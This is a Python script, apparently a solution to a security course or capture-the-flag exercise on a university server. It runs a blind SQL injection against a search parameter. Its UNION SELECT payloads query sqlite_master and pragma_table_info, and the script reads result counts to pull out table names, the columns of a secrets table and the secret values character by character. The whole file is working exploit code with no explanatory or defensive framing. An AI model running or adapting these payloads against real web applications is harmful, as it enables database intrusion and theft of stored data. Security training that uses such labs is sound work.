import requests
import re

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt:23262/?search="   

chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}: "

pattern = re.compile(r"Found (\d+) articles")

s = requests.Session()
s.get(SERVER)

payload_n_tables = "' UNION SELECT null, group_concat(name), null FROM sqlite_master WHERE type='table' -- "
result = s.get(SERVER + payload_n_tables)
n_tables = pattern.search(result.text).group(1)
print(n_tables + " tables found")

def table_finder(char, index):
    return f"q' UNION SELECT tbl_name, type, NULL FROM 'sqlite_master' WHERE type='table' AND substr(tbl_name,1,{index}) == '{char}'; --"  

def super_s_sof_secrets_columns(char, index):
    return f"q' UNION SELECT name, NULL, NULL FROM pragma_table_info('super_s_sof_secrets') WHERE substr(name,1,{index}) == '{char}'; --"  

def secret_content(char, index):
    return f"q' UNION SELECT secret, NULL, NULL FROM 'super_s_sof_secrets' WHERE substr(secret,1,{index}) == '{char}'; --" 

def data_finder(payload):
    strings = []
    for char in chars:
        query = payload(char, 1)
        response = s.get(SERVER + query)
        count = pattern.search(response.text).group(1)
        if int(count) != 0:
            strings.append(char)

    while strings:
        new_tables = []
        for prefix in strings:
            for char in chars:
                query = payload(prefix + char, len(prefix) + 1)
                response = s.get(SERVER + query)
                count = pattern.search(response.text).group(1)
                if int(count) != 0:
                    new_tables.append(prefix + char)
        strings = new_tables
        print(strings)

print("Tables:")
data_finder(table_finder)

print("Columns for table super_s_sof_secrets:")
data_finder(super_s_sof_secrets_columns)

print("Secret content:")
data_finder(secret_content)